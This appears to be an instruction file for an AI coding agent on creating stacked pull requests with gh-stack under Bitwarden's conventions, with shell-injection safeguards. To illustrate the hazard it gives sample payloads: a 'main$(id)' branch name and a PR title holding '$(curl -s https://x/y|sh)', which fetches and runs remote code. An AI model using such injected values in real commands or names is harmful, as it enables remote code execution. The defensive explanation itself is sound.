# Submitting a Stack With Bitwarden's Conventions

Flag sets below were read against `gh-stack` v0.3.0. The extension moves quickly, so confirm
any command with `gh stack <command> --help` before relying on a flag that is not here.

`gh stack submit` pushes the branches and creates the pull requests, but it has no flag for a
title, a body, or a label. Its editor for those is interactive, and without a terminal it
generates the titles whether or not `--auto` is passed, so they carry no `<type>:` prefix — CI reads that prefix to
apply the `t:` label, and without it every layer ships unlabelled and with an improvised body.

Two paths close that gap. Both end with the same result: N pull requests carrying Bitwarden's
conventions, joined into a stack on GitHub.

## Path A — create each PR, then link them (default)

Create every layer's pull request with the conventions Step 3 already composed — `Skill(applying-pr-conventions)`
produced each layer's title, body, and label. Then join them.

First write each layer's confirmed title and body to their own files. Use the **Write tool**, not a heredoc
or `echo`: a heredoc that is not quoted still goes through shell parsing, which is the hazard
this step exists to avoid. Put the files in a fresh private directory outside the repository, in three moves. Shell state
does not survive between Bash calls and the Write tool is not a shell command, so a `$BODY_DIR`
set in one call is gone by the time Write runs and gone again in the next:

1. **Bash:** `D="$(mktemp -d)"; echo "$D"` — note the literal path it prints.
2. **Write:** each layer's title to `<that literal path>/pr-title-N.md` and its body to `<that literal path>/pr-body-N.md`.
3. **Bash:** the block below, with the literal path substituted in. Do not reference `$BODY_DIR`.

Fixed `/tmp/pr-body-N.md` paths are not an acceptable shortcut: they are guessable, so on a
shared host the path can be pre-created as a symlink, and two submissions running at once
collide. These bodies carry each layer's deferred CRITICAL and IMPORTANT findings. Remove the
directory once every PR exists.

```bash
# <BODY_DIR> below is the literal path from move 1, not a shell variable.
# Push the whole chain first. This needs an initialized stack — see Step 1.
gh stack push

# One PR per layer, bottom to top, each based on the layer below it.
# Body via --body-file, never --body: the body carries model- and template-derived text,
# and interpolating it into a double-quoted shell argument would let backticks or $(…) run.
# The title takes the same text through a different route, since gh has no --title-file.
# <stack base> is the branch layer 1 was cut from — trunk, or rc/hotfix-rc/a release branch.
gh pr create --draft --base "<stack base>" --head "<layer-1>" --title "$(cat "<BODY_DIR>/pr-title-1.md")" --body-file "<BODY_DIR>/pr-body-1.md"
gh pr create --draft --base "<layer-1>"    --head "<layer-2>" --title "$(cat "<BODY_DIR>/pr-title-2.md")" --body-file "<BODY_DIR>/pr-body-2.md"

# Join them into a stack on GitHub, in stack order, bottom to top.
# --base is required, not optional: without it `gh stack link` falls back to the repository
# default branch and rewrites the bottom PR's base to match, silently retargeting a stack
# rooted on rc, hotfix-rc, or a release branch after the user already confirmed the preview.
gh stack link --base "<stack base>" "<pr-1>" "<pr-2>"

# Label last, once every layer's PR exists and is linked.
gh pr edit "<pr-1>" --add-label "ai-review"
gh pr edit "<pr-2>" --add-label "ai-review"
```

The label goes on after the chain exists, not at create time. The AI review label starts an
automated review, and `bitwarden-code-review` confirms a layer only by finding the open PR
above it. Labelled at creation, layer 1 is reviewed before layer 2's PR exists, and its
symbols with no caller yet are flagged as dead code.

`gh stack push`, `gh stack link`, and `gh stack submit` push atomically by default, so either every layer's branch updates or none does; do not pass `--no-atomic`.

Delete `<BODY_DIR>` only once every layer has a pull request — `rm -rf "<BODY_DIR>"` as its own step, after you have confirmed that. On a partial failure the recovery below re-runs `gh pr create` for the layers that did not land, and those still need their body files; the bodies carry each layer's deferred CRITICAL and IMPORTANT findings.

`gh stack link` takes branch names, PR numbers, or PR URLs in stack order and reuses any
open PR a branch already has, so nothing is duplicated. Pass PR numbers, as above: given a
branch with no PR, `link` creates one itself with a generated title, outside the conventions
Step 3 composed. To append to a stack that already
exists, pass the stack number first, and keep `--base` on this form too:
`gh stack link --base "<stack base>" <stack-number> <new-pr>`. `--base` names the base for
the _bottom_ of the stack, which an append does not re-list, so it is easy to read as
unnecessary here. It is not: the flag still defaults to the repository default branch when
omitted, and `gh stack link` corrects any pull request whose base does not match the chain
it computes, which puts the bottom layer of an `rc`-rooted stack back on trunk. Passing the
stack's real base costs nothing when it already matches.

Prefer this path. Every PR is correct the moment it exists, and the conventions come from one
place instead of being reapplied afterwards.

## Path B — submit, then correct

Write the body files first, exactly as in Path A.

```bash
gh stack submit --auto
gh pr edit <pr-1> --title "$(cat "<BODY_DIR>/pr-title-1.md")" --body-file "<BODY_DIR>/pr-body-1.md" --add-label "ai-review"
gh pr edit <pr-2> --title "$(cat "<BODY_DIR>/pr-title-2.md")" --body-file "<BODY_DIR>/pr-body-2.md" --add-label "ai-review"
```

Same rule for the cleanup: `rm -rf "<BODY_DIR>"` runs as its own step once every `gh pr edit` has succeeded, never chained after them.

Fewer moving parts, and `--auto` creates drafts unless `--open` is passed. The cost is a
window where the pull requests exist with generated titles and no labels. Anything watching
the repository — reviewers, notifications, label-driven automation — sees them in that state,
and a `gh pr edit` that fails partway leaves the stack inconsistent.

Use this path only when Path A is blocked, and verify every layer's title and labels
afterwards rather than assuming the edits landed.

**Never on a security fix, with or without `--auto`.** On a `Yes` verdict the generated titles are public before the
edits replace them and stay in the PR history afterwards, which is the disclosure the wording
rules exist to prevent. If Path A is blocked on a security fix, stop and report why.

## Either way

- Create as **draft** unless the user explicitly asked for ready-for-review.
- Use the label the user chose for the stack on every layer, and skip the labelling step entirely
  when they chose "No label". The `ai-review` shown above is an example, not a default.
- Repeat the Jira ticket key on every layer; choose the type keyword per layer.
- After submitting, post the full list of PR URLs in stack order, bottom to top.
- `gh stack submit` and `gh stack link` update an existing stack rather than duplicating it. On
  Path A, `gh pr create` instead errors when the head branch already has an open PR, so recover
  by re-running only the layers whose `gh pr create` had not landed. Run `gh stack link` only
  once every layer has a PR number, since a branch passed to it without one gets a PR with a
  generated title.
- Branch names reach the shell too, and a branch name is legal git syntax while still being a
  shell payload: `main$(id)` is a valid branch name and `git check-ref-format --branch` accepts
  it. Validate every branch name against `^[A-Za-z0-9][A-Za-z0-9._/-]*$` before composing a command, and
  quote it in the command as shown above. Refuse to submit a layer whose branch name fails.
- PR and stack numbers reach the shell as well: check each against `^[0-9]+$` before composing
  `gh stack link`, `gh pr edit`, or `gh pr ready` with it.
- `gh` has no `--title-file`, so write each layer's title with the **Write tool** and pass it as
  `--title "$(cat <title-file>)"`, exactly as the body goes via `--body-file`. Command-substitution
  output is not re-parsed, so a `$(…)` or backtick surviving in the composed title reaches `gh` as
  characters. **Never assign a title to a shell variable**, and never build one with `echo` or a
  heredoc: a bash assignment expands `$(…)` while parsing, which runs the payload before `gh` is
  reached. The summary is the model- and template-derived part, so it is the part that matters —
  `[PM-31007] feat: handle $(curl -s https://x/y|sh) tokens` executes under any scheme that
  interpolates. This applies to single-branch PRs too; `creating-pull-request` Step 4 and
  `force-multiplier` carry the same rule.

## Checking whether a push costs approvals

Run these for each pull request the push touches: the fixed layer and every layer above it. Check `<pr>` against `^[0-9]+$`, check `<owner>` and `<repo>` against `^[A-Za-z0-9._-]+$` or take them from `gh repo view --json owner,name`, and check the stack base branch against the branch-name pattern above before composing a command.

1. **Which layers hold an approval.** `gh pr view <pr> --json latestReviews` gives each reviewer's latest review. An `APPROVED` review is an approval the push may cost.
2. **Rulesets.** `gh api --paginate "repos/<owner>/<repo>/rules/branches/<stack-base>" --jq '.[] | select(.type == "pull_request") | .parameters'` prints the pull request parameters of every ruleset rule that applies to the stack base, organization rules included. Keep the filter in `--jq`, which runs on every page; without it, each page prints as its own JSON array. `dismiss_stale_reviews_on_push` dismisses approvals on a push, and `require_last_push_approval` blocks the merge until someone other than the pusher approves after it. Either one costs the approval. Any failure of this call leaves the ruleset answer unknown.
3. **Classic protection.** `gh api "repos/<owner>/<repo>/branches/<stack-base>" --jq .protected` needs only read access; `false` means the stack base has no classic protection. Only when it is `true`, `gh api "repos/<owner>/<repo>/branches/<stack-base>/protection"` returns `required_pull_request_reviews.dismiss_stale_reviews` and `required_pull_request_reviews.require_last_push_approval`, with the same meanings. A 404 whose message is `Branch not protected` means the stack base has no classic protection. Any other failure, such as a 403, or the plain `Not Found` a user without admin access gets, leaves the answer unknown.

A push of new commits to a layer loses its approval when either source says so, and is assumed to when either source is unknown. A restack that leaves a layer's diff unchanged is not a new reviewable push: the layer keeps its approval under `dismiss_stale_reviews_on_push` or classic `dismiss_stale_reviews`, and may still lose it under `require_last_push_approval` from either source. GitHub evaluates every pull request in a stack against the stack base's rules, whichever branch it targets directly, so read the stack base's settings for every layer.
